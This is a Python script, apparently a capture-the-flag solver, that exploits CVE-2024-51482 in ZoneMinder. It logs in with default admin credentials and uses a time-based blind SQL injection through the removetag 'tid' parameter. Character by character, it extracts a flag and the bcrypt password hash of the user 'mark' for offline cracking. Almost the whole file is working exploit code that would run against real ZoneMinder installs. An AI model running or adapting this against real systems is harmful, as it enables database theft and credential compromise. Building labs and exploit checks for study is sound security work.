#!/usr/bin/env python3
"""Exercise CVE-2024-51482 and extract challenge data through a time-based oracle."""
from __future__ import annotations

import http.cookiejar
import json
import os
import time
import urllib.error
from urllib.parse import urlencode
from urllib.request import HTTPCookieProcessor, Request, build_opener

BASE = os.environ.get("CCTV_BASE_URL", "http://127.0.0.1:18080")
HEADERS = {"User-Agent": "Mozilla/5.0", "Host": "cctv.ttp"}
WEB_FLAG = "TTP{cctv_web_monitor_notes_8e4d6f2a}"
FLAG_QUERY = (
    "(SELECT Data FROM Event_Data "
    "WHERE EventId=999999 AND MonitorId=1 AND FrameId=1)"
)


def assert_orphan_flag_not_exposed(session) -> None:
    event_request = Request(
        f"{BASE}/zm/index.php?view=events",
        headers=HEADERS,
        method="GET",
    )
    with session.open(event_request, timeout=10) as response:
        event_page = response.read()
    if WEB_FLAG.encode("utf-8") in event_page or b"999999" in event_page:
        raise SystemExit("orphan Event_Data Web Flag is exposed on the normal Events page")

    api_request = Request(
        f"{BASE}/zm/api/events.json?sort=Id&direction=desc&limit=100",
        headers=HEADERS,
        method="GET",
    )
    try:
        with session.open(api_request, timeout=10) as response:
            api_status = response.status
            api_body = response.read()
    except urllib.error.HTTPError as error:
        api_status = error.code
        api_body = error.read()

    if api_status not in (200, 401, 403):
        raise SystemExit(f"ZoneMinder Events API returned unexpected HTTP {api_status}")
    if WEB_FLAG.encode("utf-8") in api_body or b"999999" in api_body:
        raise SystemExit("orphan Event_Data Web Flag is exposed through the Events API")
    if api_status == 200:
        try:
            api_data = json.loads(api_body.decode("utf-8"))
        except (UnicodeDecodeError, json.JSONDecodeError) as error:
            raise SystemExit(f"ZoneMinder Events API returned invalid JSON: {error}") from error
        serialized = json.dumps(api_data, sort_keys=True)
        if WEB_FLAG in serialized or "999999" in serialized:
            raise SystemExit("orphan Event_Data Web Flag is present in Events API data")

    print("Orphan Event_Data Web Flag is hidden from normal Events UI and API: PASS")


def main() -> None:
    cookies = http.cookiejar.CookieJar()
    session = build_opener(HTTPCookieProcessor(cookies))

    login = urlencode({
        "username": "admin",
        "password": "admin",
        "action": "login",
        "view": "postlogin",
    }).encode("ascii")
    request = Request(f"{BASE}/zm/index.php", data=login, headers=HEADERS, method="POST")
    with session.open(request, timeout=10) as response:
        login_status = response.status
        login_url = response.geturl()
        login_body = response.read()

    if not any(cookie.name == "ZMSESSID" for cookie in cookies):
        body_excerpt = login_body[:600].decode("utf-8", "replace")
        raise SystemExit(
            "ZoneMinder admin login did not create a ZMSESSID session: "
            f"status={login_status}, url={login_url}, body={body_excerpt!r}"
        )

    assert_orphan_flag_not_exposed(session)

    def response_for_tid(tid: str) -> tuple[int, bytes]:
        query = urlencode([
            ("view", "request"),
            ("request", "event"),
            ("action", "removetag"),
            ("id", "999999"),
            ("tid", tid),
        ])
        request = Request(f"{BASE}/zm/index.php?{query}", headers=HEADERS, method="GET")
        try:
            with session.open(request, timeout=12) as response:
                return response.status, response.read()
        except urllib.error.HTTPError as error:
            return error.code, error.read()

    def timed_probe(tid: str) -> tuple[int, float]:
        started = time.monotonic()
        status, _ = response_for_tid(tid)
        return status, time.monotonic() - started

    # The public reproduction is time-based, not response/UNION-based:
    # ZoneMinder consumes the SELECT result in dbNumRows(), and both boolean
    # branches can end in an HTTP 500 response. Keep the tag row alive by
    # making IF() return a truthy value in both branches; id=999999 also keeps
    # the preceding parameterized DELETE away from the seeded Event_Tag rows.
    sleep_seconds = 1.5
    baseline_samples = [timed_probe("1")[1] for _ in range(3)]
    baseline_samples.sort()
    baseline = baseline_samples[len(baseline_samples) // 2]
    print(f"ZoneMinder baseline response time: {baseline:.3f}s")

    def time_condition(condition: str) -> bool:
        payload = (
            f"1 AND (SELECT IF(({condition}), "
            f"SLEEP({sleep_seconds}) + 1, 1))"
        )
        status, elapsed = timed_probe(payload)
        if status not in (200, 500):
            raise SystemExit(
                f"ZoneMinder timing oracle returned unexpected HTTP {status} "
                f"for condition {condition!r}"
            )

        delta = elapsed - baseline
        threshold = sleep_seconds * 0.6
        if delta >= threshold:
            return True
        if delta <= sleep_seconds * 0.3:
            return False
        raise SystemExit(
            f"ZoneMinder timing oracle was ambiguous for {condition!r}: "
            f"status={status}, elapsed={elapsed:.2f}s, baseline={baseline:.2f}s, "
            f"delta={delta:.2f}s"
        )

    if not time_condition("1=1"):
        raise SystemExit("ZoneMinder timing oracle failed its TRUE-condition calibration")
    if time_condition("1=2"):
        raise SystemExit("ZoneMinder timing oracle failed its FALSE-condition calibration")
    print("CVE-2024-51482 conditional SLEEP oracle: PASS")

    def extract_sql_value(expression: str, max_length: int = 128) -> str:
        low, high = 0, max_length

        # Binary-search the value length using the conditional timing oracle.
        while low <= high:
            middle = (low + high) // 2
            if time_condition(f"LENGTH(({expression})) > {middle}"):
                low = middle + 1
            else:
                high = middle - 1

        value_length = low
        if value_length <= 0 or value_length > max_length:
            raise SystemExit(f"Unexpected SQLi value length: {value_length}")

        characters = []
        for position in range(1, value_length + 1):
            low, high = 32, 126
            while low <= high:
                middle = (low + high) // 2
                condition = (
                    f"ASCII(SUBSTRING(({expression}), {position}, 1)) > {middle}"
                )
                if time_condition(condition):
                    low = middle + 1
                else:
                    high = middle - 1

            if not 32 <= low <= 126:
                raise SystemExit(
                    f"Could not recover printable SQLi character at position {position}"
                )
            characters.append(chr(low))

        return "".join(characters)

    extracted_web_flag = extract_sql_value(FLAG_QUERY)

    if extracted_web_flag != WEB_FLAG:
        raise SystemExit(
            "CVE-2024-51482 returned a Web Flag that differs from the Flag Manifest: "
            f"{extracted_web_flag!r}"
        )

    print(f"WEB_FLAG={extracted_web_flag}")
    print("CVE-2024-51482 boolean SQLi extracted the Web Flag character by character: PASS")

    # Recover the mark bcrypt hash through the same authenticated boolean oracle.
    # The hash is cracked offline by John using the pinned RockYou-10 subset.
    hash_expression = "(SELECT Password FROM Users WHERE Username='mark')"
    mark_hash = extract_sql_value(hash_expression, max_length=60)
    if not mark_hash.startswith("$2y$10$") or len(mark_hash) != 60:
        raise SystemExit(f"SQLi returned an invalid mark bcrypt hash: {mark_hash!r}")
    print(f"MARK_BCRYPT_HASH={mark_hash}")
    print("CVE-2024-51482 boolean SQLi extracted mark bcrypt hash: PASS")


if __name__ == "__main__":
    main()
